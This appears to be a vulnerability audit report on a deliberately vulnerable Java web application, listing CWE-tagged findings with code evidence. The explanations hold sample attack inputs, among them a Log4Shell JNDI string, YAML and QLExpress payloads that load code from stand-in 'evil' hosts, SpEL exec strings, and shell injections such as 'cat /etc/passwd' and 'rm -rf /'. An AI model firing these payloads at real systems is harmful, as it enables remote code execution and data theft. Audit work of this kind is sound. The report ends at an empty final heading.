
## src/main/java/org/joychou/RMI/Server.java

### [HIGH] Unauthenticated RMI service exposed, enabling remote deserialization attacks
- **File**: `src/main/java/org/joychou/RMI/Server.java:19-22`
- **CWE**: CWE-502 (Deserialization of Untrusted Data) / CWE-306 (Missing Authentication for Critical Function)
- **Evidence**:
```
Hello stub = (Hello) UnicastRemoteObject.exportObject(obj, 0);
LocateRegistry.createRegistry(1099);
Registry registry = LocateRegistry.getRegistry();
registry.bind("Hello", stub);
```
- **Explanation**: The application exposes a Java RMI registry on port 1099 with no authentication or transport security. Any network client that can reach port 1099 can interact with the RMI endpoint. RMI endpoints deserialize attacker-controlled data during remote method invocation and registry lookups; if gadget classes (e.g., Commons-Collections, and in this case the `org.joychou` codebase itself, which is a known Java security testbed containing gadget chains) are present on the server classpath, an attacker can achieve unauthenticated Remote Code Execution. Additionally, the RMI class-loading feature (`java.rmi.server.codebase`) can be abused to make the server load and instantiate attacker-supplied classes. Impact: full server compromise. Mitigation: restrict network access, enable JEP 290 serialization filters, and avoid exposing RMI publicly.

## src/main/java/org/joychou/controller/CommandInject.java

### [CRITICAL] OS command injection via user-controlled `filepath` parameter
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:27`
- **CWE**: CWE-78
- **Evidence**:
```
String[] cmdList = new String[]{"sh", "-c", "ls -la " + filepath};
ProcessBuilder builder = new ProcessBuilder(cmdList);
```
- **Explanation**: The `filepath` request parameter is concatenated directly into a command string executed by `sh -c`. An attacker can request `/codeinject?filepath=/tmp;cat /etc/passwd` (or use `|`, `&&`, backticks, `$(...)`) to execute arbitrary commands on the server with the privileges of the application, leading to full system compromise.

### [CRITICAL] OS command injection via `Host` header
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:44`
- **CWE**: CWE-78
- **Evidence**:
```
String host = request.getHeader("host");
...
String[] cmdList = new String[]{"sh", "-c", "curl " + host};
```
- **Explanation**: The attacker-controlled `Host` HTTP header is concatenated into a shell command. Sending `Host: hacked;cat /etc/passwd` (or `; rm -rf /`, reverse shells, etc.) to `/codeinject/host` executes arbitrary OS commands on the server.

### [MEDIUM] Command injection relies on blacklist filter rather than safe API
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:57`
- **CWE**: CWE-78
- **Evidence**:
```
String filterFilePath = SecurityUtil.cmdFilter(filepath);
...
String[] cmdList = new String[]{"sh", "-c", "ls -la " + filterFilePath};
```
- **Explanation**: Even the "secured" endpoint still builds a shell command by string concatenation and depends on a blacklist filter (`cmdFilter`) to block metacharacters. Blacklist filters are commonly bypassable (e.g., encoding tricks, newline characters, or characters the filter misses), so any bypass yields arbitrary command execution. The safe fix is to avoid `sh -c` and pass the path as a separate `ProcessBuilder` argument.

## src/main/java/org/joychou/controller/Cors.java

### [HIGH] CORS reflects arbitrary Origin with credentials
- **File**: `src/main/java/org/joychou/controller/Cors.java:28-29`
- **CWE**: CWE-942
- **Evidence**:
```
String origin = request.getHeader("origin");
response.setHeader("Access-Control-Allow-Origin", origin); // set origin from header
response.setHeader("Access-Control-Allow-Credentials", "true");  // allow cookie
```
- **Explanation**: The `Access-Control-Allow-Origin` header is set to the attacker-controlled `Origin` header together with `Access-Control-Allow-Credentials: true`. Any malicious site can read the authenticated response (including `info` with personal data) cross-origin with cookies, enabling data theft via the victim's session.

### [MEDIUM] CORS wildcard with sensitive data exposure
- **File**: `src/main/java/org/joychou/controller/Cors.java:36`
- **CWE**: CWE-942
- **Evidence**:
```
response.setHeader("Access-Control-Allow-Origin", "*");
```
- **Explanation**: `/cors/vuln/setHeader` returns personal info (name, phone) readable by any origin. Without credentials this is limited, but it still exposes sensitive data to arbitrary third-party sites via CORS.

### [MEDIUM] Null/empty Origin reflected into ACAO header
- **File**: `src/main/java/org/joychou/controller/Cors.java:110-114`
- **CWE**: CWE-942
- **Evidence**:
```
if (origin != null && SecurityUtil.checkURL(origin) == null) {
    return "Origin is not safe.";
}
response.setHeader("Access-Control-Allow-Origin", origin);
response.setHeader("Access-Control-Allow-Credentials", "true");
```
- **Explanation**: When `Origin` is null (e.g., requests from sandboxed iframes, `file://` pages, or cross-origin redirects that strip Origin), the header is set to the literal string "null" with `Allow-Credentials: true`. Browsers treat `Origin: null` as a distinct value, so an attacker crafting such requests (e.g., via sandboxed iframe) can read the authenticated response (`LoginUtils.getUserInfo2JsonStr`) cross-origin with cookies.

## src/main/java/org/joychou/controller/Deserialize.java

### [CRITICAL] Unsafe Java deserialization of attacker-controlled cookie (RCE)
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:49-50`
- **CWE**: CWE-502
- **Evidence**:
```
byte[] decoded = Base64.getDecoder().decode(rememberMe);

ByteArrayInputStream bytes = new ByteArrayInputStream(decoded);
ObjectInputStream in = new ObjectInputStream(bytes);
in.readObject();
```
- **Explanation**: The `rememberMe` cookie value is fully attacker-controlled and is Base64-decoded then passed directly to a native `ObjectInputStream.readObject()` with no class filtering. An attacker can supply a ysoserial gadget-chain payload (e.g. CommonsCollections) in the cookie to achieve unauthenticated remote code execution on the server.

### [CRITICAL] Jackson polymorphic deserialization via `enableDefaultTyping` (RCE)
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:91-93`
- **CWE**: CWE-502
- **Evidence**:
```
ObjectMapper mapper = new ObjectMapper();
mapper.enableDefaultTyping();
...
Object obj = mapper.readValue(payload, Object.class);
```
- **Explanation**: The user-supplied `payload` parameter is deserialized with default typing enabled, allowing the attacker to instantiate arbitrary classes (e.g. JNDI-based gadgets like `JndiRealmFactory`, as hinted in the comment on line 87) and achieve remote code execution. The endpoint is unauthenticated (`@RequestMapping` with no auth checks).

### [MEDIUM] Blacklist-based deserialization filter is bypassable
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:76-77`
- **CWE**: CWE-694
- **Evidence**:
```
AntObjectInputStream in = new AntObjectInputStream(bytes);  // throw InvalidClassException
in.readObject();
```
- **Explanation**: The "secured" endpoint relies on a blacklist (`AntObjectInputStream`) to block known gadget classes. Blacklist filters are inherently bypassable by any gadget chain not on the list (e.g. other libraries on the classpath), so deserialization of untrusted cookie data still remains exploitable. A whitelist (allow-list of expected classes) should be used instead.

## src/main/java/org/joychou/controller/Fastjson.java

### [CRITICAL] Insecure Fastjson deserialization allowing arbitrary code execution
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:23`
- **CWE**: CWE-502
- **Evidence**:
```
JSONObject ob = JSON.parseObject(params);
```
- **Explanation**: The endpoint passes attacker-controlled POST body directly to `JSON.parseObject` with no `@type` restriction or safe mode. Depending on the bundled fastjson version, an attacker can supply a `{"@type":"..."}` payload (e.g., the TemplatesImpl gadget shown in the `main` method at line 32–33, which requires `Feature.SupportNonPublicField`, or JNDI-based gadgets like `com.sun.rowset.JdbcRowSetImpl` for versions ≤1.2.47/1.2.68 without safe mode) to achieve remote code execution. The hardcoded exploit payload in the file confirms the application is vulnerable to fastjson deserialization RCE. Impact: full server compromise.

## src/main/java/org/joychou/controller/FileUpload.java

### [HIGH] Path traversal via attacker-controlled filename in file upload
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:62` (also lines 92, 144)
- **CWE**: CWE-22
- **Evidence**:
```java
Path path = Paths.get(UPLOADED_FOLDER + file.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: `MultipartFile.getOriginalFilename()` is fully attacker-controlled and may contain `../` sequences (e.g. `../../etc/cron.d/shell` or `../../webapps/app/shell.jsp`). The filename is concatenated directly to `/tmp/` with no normalization or basename extraction, so an attacker can write arbitrary files to any location writable by the application user, leading to remote code execution (e.g. overwriting cron jobs, SSH keys, or webapp JSPs). The same flaw exists in `uploadPicture` (line 92/144), where the suffix whitelist does not prevent traversal — a payload like `../../../root/.ssh/authorized_keys.jpg` passes all three checks (suffix `.jpg`, benign MIME, valid image content) yet is written outside `/tmp/`.

### [LOW] Unhandled exception on filename without extension causes DoS
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:90`
- **CWE**: CWE-248
- **Evidence**:
```java
String Suffix = fileName.substring(fileName.lastIndexOf("."));
```
- **Explanation**: If the uploaded filename contains no `.` (or `getOriginalFilename()` returns null), `lastIndexOf(".")` returns -1 (or NPE), throwing `StringIndexOutOfBoundsException`/`NullPointerException` that propagates out of the controller, causing a 500 error. Minor availability issue, not exploitable for code execution.

## src/main/java/org/joychou/controller/Jwt.java

### [LOW] Session cookie missing HttpOnly flag
- **File**: `src/main/java/org/joychou/controller/Jwt.java:40-45`
- **CWE**: CWE-1004
- **Evidence**:
```java
Cookie cookie = new Cookie(COOKIE_NAME, token);

cookie.setMaxAge(86400);    // 1 DAY
cookie.setPath("/");
cookie.setSecure(true);
response.addCookie(cookie);
```
- **Explanation**: The JWT authentication token is stored in a cookie without the `HttpOnly` attribute, so any XSS on the site can read the token via `document.cookie` and reuse it for session hijacking. Adding `cookie.setHttpOnly(true)` mitigates this.

Note: whether `/jwt/getName` is exploitable (e.g., accepting JWTs with an attacker-forged signature or injecting XSS via the nickname) depends on `JwtUtils.getNicknameByJavaJwt`, which is not shown; if it decodes the token without verifying the signature, that would be a critical authentication bypass.

## src/main/java/org/joychou/controller/Log4j.java

### [CRITICAL] Log4Shell – JNDI lookup injection via user-controlled log input
- **File**: `src/main/java/org/joychou/controller/Log4j.java:20`
- **CWE**: CWE-917 (improper neutralization of special elements in expression language statement) / CWE-502
- **Evidence**:
```
@RequestMapping(value = "/log4j")
public String log4j(String token) {
    logger.error(token);
    return token;
}
```
- **Explanation**: The attacker-supplied `token` request parameter is passed directly to Log4j2 logging. If a vulnerable Log4j2 version (< 2.15, per the comment "Fix: Update log4j to lastet version") is on the classpath, the message is interpolated and `${jndi:ldap://attacker.com/x}` triggers a JNDI lookup, causing the server to fetch and deserialize a remote class from an attacker-controlled LDAP/RMI server, resulting in unauthenticated remote code execution (Log4Shell, CVE-2021-44228).

## src/main/java/org/joychou/controller/PathTraversal.java

### [HIGH] Path Traversal in `/path_traversal/vul` endpoint
- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:24-27`
- **CWE**: CWE-22
- **Evidence**:
```
@GetMapping("/path_traversal/vul")
public String getImage(String filepath) throws IOException {
    return getImgBase64(filepath);
}
...
File f = new File(imgFile);
if (f.exists() && !f.isDirectory()) {
    byte[] data = Files.readAllBytes(Paths.get(imgFile));
```
- **Explanation**: The `filepath` request parameter is used directly to read a file with no validation or canonicalization. An attacker can request `?filepath=../../../../../etc/passwd` (or any absolute path like `/etc/shadow`) to read arbitrary files on the server, with contents returned base64-encoded. The `/sec` endpoint relies on `SecurityUtil.pathFilter`, but the vulnerable endpoint has no such check.

## src/main/java/org/joychou/controller/QLExpress.java

### [CRITICAL] Remote Code Execution via QLExpress expression injection
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:26`
- **CWE**: CWE-94
- **Evidence**:
```
String express = WebUtils.getRequestBody(req);
...
Object r = runner.execute(express, context, null, true, false);
```
- **Explanation**: The raw HTTP request body is passed directly to `ExpressRunner.execute()`. QLExpress supports full Java syntax, so an attacker can POST an expression such as `new java.net.URLClassLoader([new java.net.URL('http://evil:8888/')]).loadClass('Hello').newInstance()` (as shown in the code's own comment) or `Runtime.getRuntime().exec("...")` to achieve unauthenticated remote code execution on the server. The `/sec` endpoint mitigates this via `setForbidInvokeSecurityRiskMethods`, but `/vuln1` has no sandboxing at all.

## src/main/java/org/joychou/controller/Rce.java

### [CRITICAL] OS command injection via Runtime.exec
- **File**: `src/main/java/org/joychou/controller/Rce.java:36`
- **CWE**: CWE-78
- **Evidence**:
```
public String CommandExec(String cmd) {
    Runtime run = Runtime.getRuntime();
    ...
    Process p = run.exec(cmd);
```
- **Explanation**: The user-supplied `cmd` request parameter is passed directly to `Runtime.exec`, allowing arbitrary OS command execution by any unauthenticated caller (e.g. `/rce/runtime/exec?cmd=id`), with output returned in the response.

### [CRITICAL] OS command injection via ProcessBuilder
- **File**: `src/main/java/org/joychou/controller/Rce.java:68`
- **CWE**: CWE-78
- **Evidence**:
```
String[] arrCmd = {"/bin/sh", "-c", cmd};
ProcessBuilder processBuilder = new ProcessBuilder(arrCmd);
```
- **Explanation**: The `cmd` parameter is executed through `/bin/sh -c`, so shell metacharacters allow arbitrary command execution (e.g. `/rce/ProcessBuilder?cmd=cat+/etc/passwd`).

### [CRITICAL] Remote code execution via user-controlled script URL loaded into JS engine
- **File**: `src/main/java/org/joychou/controller/Rce.java:99-100`
- **CWE**: CWE-94
- **Evidence**:
```
String cmd = String.format("load(\"%s\")", jsurl);
engine.eval(cmd, bindings);
```
- **Explanation**: The `jsurl` parameter is embedded into a Nashorn `load()` call, causing the server to fetch and execute attacker-controlled JavaScript with full Java access (`java.lang.Runtime...`), resulting in arbitrary code execution. The URL can also break out of the string literal to inject arbitrary script code.

### [CRITICAL] Unsafe YAML deserialization leading to RCE
- **File**: `src/main/java/org/joychou/controller/Rce.java:112-113`
- **CWE**: CWE-502
- **Evidence**:
```
Yaml y = new Yaml();
y.load(content);
```
- **Explanation**: `new Yaml()` without `SafeConstructor` allows arbitrary type instantiation via global tags. An attacker can supply a payload like `!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["http://evil/yaml-payload.jar"]]]]` to load a remote jar and execute arbitrary code.

### [CRITICAL] Arbitrary code execution via GroovyShell
- **File**: `src/main/java/org/joychou/controller/Rce.java:128-129`
- **CWE**: CWE-94
- **Evidence**:
```
GroovyShell groovyShell = new GroovyShell();
groovyShell.evaluate(content);
```
- **Explanation**: The `content` request parameter is evaluated as Groovy code, giving unauthenticated attackers arbitrary code/command execution (e.g. `/rce/groovy?content="id".execute().text`).

## src/main/java/org/joychou/controller/SQLI.java

### [CRITICAL] SQL Injection in JDBC Statement concatenation
- **File**: `src/main/java/org/joychou/controller/SQLI.java:65`
- **CWE**: CWE-89
- **Evidence**:
```
Statement statement = con.createStatement();
String sql = "select * from users where username = '" + username + "'";
logger.info(sql);
ResultSet rs = statement.executeQuery(sql);
```
- **Explanation**: The `username` request parameter is concatenated directly into the SQL query and executed via `Statement`. An attacker can inject e.g. `?username=' OR '1'='1` to dump all users (including password hashes) or use UNION/error-based injection to extract arbitrary data from the database.

### [CRITICAL] SQL Injection despite PreparedStatement usage (no placeholder)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:149`
- **CWE**: CWE-89
- **Evidence**:
```
String sql = "select * from users where username = '" + username + "'";
PreparedStatement st = con.prepareStatement(sql);
```
- **Explanation**: The user input is concatenated into the SQL string before `prepareStatement` is called, so no parameterization occurs. Injection via `?username=joychou' or 'a'='a` bypasses the query logic and allows extraction of all user records or arbitrary data.

### [HIGH] SQL Injection via MyBatis `${}` mapping (vuln01)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:183`
- **CWE**: CWE-89
- **Evidence**:
```
return userMapper.findByUserNameVuln01(username);
```
- **Explanation**: The mapper (per the documented query `select * from users where username = 'joychou' or '1'='1'`) interpolates the raw parameter with `${}` instead of `#{}`, so the request parameter is injected directly into the SQL. Attackers can return all rows or use UNION-based injection to read arbitrary tables.

### [HIGH] SQL Injection via MyBatis `${}` mapping (vuln02)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:193`
- **CWE**: CWE-89
- **Evidence**:
```
return userMapper.findByUserNameVuln02(username);
```
- **Explanation**: The LIKE query interpolates the parameter unsafely (`'%joychou' or '1'='1%'`), allowing injection that bypasses the filter and returns all user records, or arbitrary SQL injection via the unsanitized string.

### [HIGH] SQL Injection in ORDER BY clause (vuln03)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:203`
- **CWE**: CWE-89
- **Evidence**:
```
return userMapper.findByUserNameVuln03(sort);
```
- **Explanation**: The `sort` parameter is interpolated into an `ORDER BY` clause where parameterization is impossible, so `${}` injection is exploitable (e.g. `?sort=id desc--`). Depending on the DBMS, this can be escalated to full data extraction via error-based or time-based techniques.

## src/main/java/org/joychou/controller/SSRF.java

### [CRITICAL] SSRF via user-controlled URL in multiple endpoints
- **File**: `src/main/java/org/joychou/controller/SSRF.java:44-47`
- **CWE**: CWE-918
- **Evidence**:
```
@RequestMapping(value = "/urlConnection/vuln", method = {RequestMethod.POST, RequestMethod.GET})
public String URLConnectionVuln(String url) {
    return HttpUtils.URLConnection(url);
}
```
- **Explanation**: The `url` parameter is passed directly to `HttpUtils.URLConnection` with no protocol or host validation. An attacker can request `file:///etc/passwd`, `http://169.254.169.254/latest/meta-data/` (cloud metadata), or internal services, and the response body is returned to the attacker. Follow-redirects is enabled by default, so even an allowlisted external URL can redirect to internal targets.

### [CRITICAL] SSRF with arbitrary protocol support (file/ftp/jar/netdoc) via openStream
- **File**: `src/main/java/org/joychou/controller/SSRF.java:118-146`
- **CWE**: CWE-918
- **Evidence**:
```
URL u = new URL(url);
inputStream = u.openStream(); // send request
```
- **Explanation**: No validation of the `url` parameter. `URL.openStream()` supports `file`, `ftp`, `jar`, `http`, `netdoc` protocols, allowing local file read (`file:///etc/passwd`), internal network scanning, and cloud metadata theft; content is streamed back to the attacker.

### [HIGH] SSRF via HttpAsyncClients without any check
- **File**: `src/main/java/org/joychou/controller/SSRF.java:265-268`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/HttpSyncClients/vuln")
public String HttpSyncClients(@RequestParam("url") String url) {
    return HttpUtils.HttpAsyncClients(url);
}
```
- **Explanation**: User-supplied URL is fetched with no SSRF hook or protocol check; attacker can reach internal hosts/services and read the response. Redirects are followed by default.

### [HIGH] SSRF via RestTemplate without validation
- **File**: `src/main/java/org/joychou/controller/SSRF.java:285-290`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/restTemplate/vuln2")
public String RestTemplateUrl(String url){
    ...
    return httpService.RequestHttp(url, headers);
}
```
- **Explanation**: No `isHttp` check or SSRF hook; attacker-controlled URL is fetched server-side and the body returned, enabling access to internal services and cloud metadata endpoints.

### [HIGH] SSRF via Hutool HttpUtil.get without validation
- **File**: `src/main/java/org/joychou/controller/SSRF.java:298-301`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/hutool/vuln")
public String hutoolHttp(String url){
    return HttpUtil.get(url);
}
```
- **Explanation**: Unvalidated user URL is fetched server-side; response returned to attacker, allowing internal network access and metadata service reads.

### [HIGH] SSRF protection bypassable via DNS rebinding (TOCTOU)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:308-315`
- **CWE**: CWE-918 (DNS rebinding / TOCTOU, CWE-367)
- **Evidence**:
```
java.security.Security.setProperty("networkaddress.cache.negative.ttl" , "0");
if (!SecurityUtil.checkSSRFWithoutRedirect(url)) {
    return "Dangerous url";
}
return HttpUtil.get(url);
```
- **Explanation**: The URL is validated by DNS resolution, then fetched separately. Setting the negative TTL to 0 (and no positive TTL pinning) allows an attacker controlling a DNS record to return a safe public IP during `checkSSRFWithoutRedirect` and an internal/private IP (e.g., 169.254.169.254) during the actual `HttpUtil.get` request, bypassing the check entirely (classic check-then-use DNS rebinding).

### [MEDIUM] HTTP header injection via unvalidated filename in Content-Disposition
- **File**: `src/main/java/org/joychou/controller/SSRF.java:123-125`
- **CWE**: CWE-113
- **Evidence**:
```
String downLoadImgFileName = WebUtils.getNameWithoutExtension(url) + "." + WebUtils.getFileExtension(url);
response.setHeader("content-disposition", "attachment;fileName=" + downLoadImgFileName);
```
- **Explanation**: The filename is derived from the user-controlled `url` without sanitization. Depending on `WebUtils` behavior, characters such as `%0d%0a` (if decoded) or control characters could inject response headers (response splitting), enabling cache poisoning or XSS. At minimum, untrusted data is placed unsanitized into a response header.

## src/main/java/org/joychou/controller/SSTI.java

### [CRITICAL] Server-Side Template Injection (RCE) via Velocity.evaluate
- **File**: `src/main/java/org/joychou/controller/SSTI.java:37`
- **CWE**: CWE-1336
- **Evidence**:
```
@GetMapping("/velocity")
public void velocity(String template) {
    ...
    Velocity.evaluate(context, swOut, "test", template);
}
```
- **Explanation**: The unauthenticated `template` request parameter is passed directly into `Velocity.evaluate`, which evaluates it as a Velocity template. An attacker can inject template directives such as `#set($e="e");$e.getClass().forName("java.lang.Runtime")...` to invoke arbitrary Java methods, achieving unauthenticated remote code execution on the server.

## src/main/java/org/joychou/controller/SpEL.java

### [CRITICAL] SpEL Expression Injection leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/SpEL.java:27`
- **CWE**: CWE-917
- **Evidence**:
```
ExpressionParser parser = new SpelExpressionParser();
return parser.parseExpression(value).getValue().toString();
```
- **Explanation**: The user-supplied `value` request parameter is parsed and evaluated directly as a SpEL expression with the default (powerful) evaluation context. An attacker can send `?value=T(java.lang.Runtime).getRuntime().exec("open -a Calculator")` (or any arbitrary Java code, e.g. `new java.io...`) to achieve unauthenticated remote code execution on the server.

### [CRITICAL] SpEL Template Injection leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/SpEL.java:39-40`
- **CWE**: CWE-917
- **Evidence**:
```
StandardEvaluationContext context = new StandardEvaluationContext();
SpelExpressionParser parser = new SpelExpressionParser();
Expression expression = parser.parseExpression(value, new TemplateParserContext());
Object x = expression.getValue(context);    // trigger vulnerability point
```
- **Explanation**: User-controlled `value` is parsed as a SpEL template and evaluated with a `StandardEvaluationContext`, which permits type references and method invocation. An attacker sends `?value=#{T(java.lang.Runtime).getRuntime().exec('calc')}` to execute arbitrary OS commands, resulting in full server compromise.

## src/main/java/org/joychou/controller/URLRedirect.java

### [HIGH] Open redirect via user-controlled URL in redirect view
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:32-33`
- **CWE**: CWE-601
- **Evidence**:
```
@GetMapping("/redirect")
public String redirect(@RequestParam("url") String url) {
    return "redirect:" + url;
}
```
- **Explanation**: The `url` request parameter is concatenated directly into the Spring `redirect:` view name with no validation or whitelist check. An attacker can craft a link like `/urlRedirect/redirect?url=https://evil.example.com` and any user clicking it is redirected to an attacker-controlled site, enabling phishing and credential-harvesting campaigns that appear to originate from the trusted application.

### [HIGH] Open redirect via user-controlled Location header
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:42-45`
- **CWE**: CWE-601
- **Evidence**:
```
String url = request.getParameter("url");
response.setStatus(HttpServletResponse.SC_MOVED_PERMANENTLY); // 301 redirect
response.setHeader("Location", url);
```
- **Explanation**: The `url` parameter is placed directly into the `Location` header with no validation. An attacker can supply an absolute URL (e.g., `https://evil.example.com`) causing a 301 redirect to an arbitrary external site. Because the status is 301 (permanent), browsers and intermediaries may cache the malicious redirect, amplifying the phishing impact.

### [HIGH] Open redirect via user-controlled sendRedirect
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:54-56`
- **CWE**: CWE-601
- **Evidence**:
```
String url = request.getParameter("url");
response.sendRedirect(url); // 302 redirect
```
- **Explanation**: `response.sendRedirect()` is called with an unvalidated, fully attacker-controlled parameter. Supplying an absolute URL such as `http://evil.example.com` redirects victims to any external site, enabling phishing and open-redirect-based token/SSO leakage (e.g., redirect_uri abuse). The safe variant using `SecurityUtil.checkURL` exists in the same file but is not applied here.

## src/main/java/org/joychou/controller/XSS.java

### [HIGH] Reflected XSS via unencoded request parameter
- **File**: `src/main/java/org/joychou/controller/XSS.java:29-31`
- **CWE**: CWE-79
- **Evidence**:
```
@RequestMapping("/reflect")
@ResponseBody
public static String reflect(String xss) {
    return xss;
}
```
- **Explanation**: The `xss` request parameter is returned directly in the HTTP response body without HTML encoding. An attacker can craft a URL like `/xss/reflect?xss=<script>alert(1)</script>` and send it to a victim; the injected script executes in the victim's browser in the application's origin, enabling cookie theft, session hijacking, or phishing.

### [HIGH] Stored XSS via cookie value reflected without encoding
- **File**: `src/main/java/org/joychou/controller/XSS.java:42-44, 57-58`
- **CWE**: CWE-79
- **Evidence**:
```
Cookie cookie = new Cookie("xss", xss);
response.addCookie(cookie);
...
public String show(@CookieValue("xss") String xss) {
    return xss;
}
```
- **Explanation**: Step 1 stores an attacker-controlled string in the victim's `xss` cookie without validation; Step 2 returns the cookie value verbatim in the response body. An attacker who can set or influence the cookie (e.g., via a subdomain cookie-injection attack or by luring the victim to the store endpoint) achieves persistent XSS: any subsequent visit to `/xss/stored/show` executes the injected script in the trusted origin.

## src/main/java/org/joychou/controller/XStreamRce.java

### [CRITICAL] XStream insecure deserialization leading to RCE
- **File**: `src/main/java/org/joychou/controller/XStreamRce.java:28`
- **CWE**: CWE-502
- **Evidence**:
```
XStream xstream = new XStream(new DomDriver());
xstream.addPermission(AnyTypePermission.ANY); // This will cause all XStream versions to be affected.
xstream.fromXML(xml);
```
- **Explanation**: The endpoint deserializes attacker-controlled XML from the request body with `AnyTypePermission.ANY`, allowing arbitrary class instantiation. An attacker can POST a gadget-chain payload (e.g., `ProcessBuilder`/`EventHandler` based) as `application/xml` to `/xstream` to achieve remote code execution on the server, regardless of XStream version since the type allowlist is fully disabled.

## src/main/java/org/joychou/controller/XXE.java

### [HIGH] XXE in XMLReader parsing of user-controlled body
- **File**: `src/main/java/org/joychou/controller/XXE.java:53-54`
- **CWE**: CWE-611
- **Evidence**:
```
XMLReader xmlReader = XMLReaderFactory.createXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));  // parse xml
```
- **Explanation**: The default `XMLReader` resolves external entities. An attacker POSTs XML with a DOCTYPE defining an external entity (e.g. `file:///etc/passwd` or `http://attacker/`), causing local file disclosure or SSRF.

### [HIGH] XXE in SAXBuilder (JDOM2)
- **File**: `src/main/java/org/joychou/controller/XXE.java:92-94`
- **CWE**: CWE-611
- **Evidence**:
```
SAXBuilder builder = new SAXBuilder();
builder.build(new InputSource(new StringReader(body)));  // cause xxe
```
- **Explanation**: Default JDOM2 `SAXBuilder` enables external entity resolution; attacker-supplied DOCTYPE/entities allow file read and SSRF.

### [HIGH] XXE in dom4j SAXReader
- **File**: `src/main/java/org/joychou/controller/XXE.java:129-131`
- **CWE**: CWE-611
- **Evidence**:
```
SAXReader reader = new SAXReader();
reader.read(new InputSource(new StringReader(body))); // cause xxe
```
- **Explanation**: No DTD/entity features disabled; external entities in the request body are resolved, enabling file disclosure/SSRF.

### [HIGH] XXE in SAXParser
- **File**: `src/main/java/org/joychou/controller/XXE.java:166-168`
- **CWE**: CWE-611
- **Evidence**:
```
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser parser = spf.newSAXParser();
parser.parse(new InputSource(new StringReader(body)), new DefaultHandler());
```
- **Explanation**: Factory features not hardened; external entities resolved from attacker XML.

### [HIGH] XXE in Apache Commons Digester
- **File**: `src/main/java/org/joychou/controller/XXE.java:204-205`
- **CWE**: CWE-611
- **Evidence**:
```
Digester digester = new Digester();
digester.parse(new StringReader(body));  // parse xml
```
- **Explanation**: Digester's underlying SAX parser resolves external entities from user input.

### [HIGH] XXE in DocumentBuilder with response echo
- **File**: `src/main/java/org/joychou/controller/XXE.java:239-242`
- **CWE**: CWE-611
- **Evidence**:
```
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
DocumentBuilder db = dbf.newDocumentBuilder();
InputSource is = new InputSource(request.getInputStream());
Document document = db.parse(is);  // parse xml
```
- **Explanation**: Default DocumentBuilderFactory resolves external entities; additionally the parsed node content is returned in the response (lines 245-255), making this a directly exploitable non-blind XXE for arbitrary local file read.

### [HIGH] XXE via XInclude
- **File**: `src/main/java/org/joychou/controller/XXE.java:292-298`
- **CWE**: CWE-611
- **Evidence**:
```
dbf.setXIncludeAware(true);   // 支持XInclude
dbf.setNamespaceAware(true);  // 支持XInclude
...
Document document = db.parse(is);  // parse xml
```
- **Explanation**: XInclude is explicitly enabled without disabling external entities; an attacker can use `<xi:include href="file:///etc/passwd" parse="text"/>` to read local files (echoed via `response()` logging).

### [HIGH] XXE in XMLReader obtained from default SAXParserFactory
- **File**: `src/main/java/org/joychou/controller/XXE.java:348-351`
- **CWE**: CWE-611
- **Evidence**:
```
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser saxParser = spf.newSAXParser();
XMLReader xmlReader = saxParser.getXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));
```
- **Explanation**: No features set on the reader; external entities in the POST body are resolved.

### [HIGH] XXE in dom4j DocumentHelper.parseText
- **File**: `src/main/java/org/joychou/controller/XXE.java:392`
- **CWE**: CWE-611
- **Evidence**:
```
DocumentHelper.parseText(body); // parse xml
```
- **Explanation**: `DocumentHelper.parseText` uses a default SAXReader that resolves external entities (fixed only in dom4j ≥ 2.1.1); attacker-controlled XML enables file read/SSRF.

### [HIGH] XXE via Spring Data ProjectedPayload XML binding (CVE-2018-1259)
- **File**: `src/main/java/org/joychou/controller/XXE.java:419-423`
- **CWE**: CWE-611
- **Evidence**:
```
@PostMapping(value = "/xmlbeam/vuln")
HttpEntity<String> post(@RequestBody UserPayload user) {
```
- **Explanation**: XML Beam projection of an XML request body is vulnerable to XXE (CVE-2018-1259) when the XMLBeam library version is unpatched; attacker-supplied DOCTYPE/entities allow local file read or SSRF.

## src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java

### [HIGH] XXE via malicious XLSX upload parsed by Apache POI
- **File**: `src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java:46`
- **CWE**: CWE-611
- **Evidence**:
```
XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
- **Explanation**: The endpoint accepts an attacker-controlled file upload and parses it as an OOXML workbook. With poi-ooxml ≤ 3.10, the XML parser used to read the package parts (e.g., `[Content_Types].xml`) does not disable external entities, so an attacker can upload a crafted XLSX containing a DTD with an external entity to read local files (e.g., `/etc/passwd`) or perform SSRF. Since the parsed cell contents are returned in the HTTP response, exfiltrated data can be read back directly. Fix: upgrade poi-ooxml to ≥ 3.15 (also mitigates the associated DoS in ≤ 3.14) or explicitly harden the XML parser (disable DTDs/external entities).

## src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java

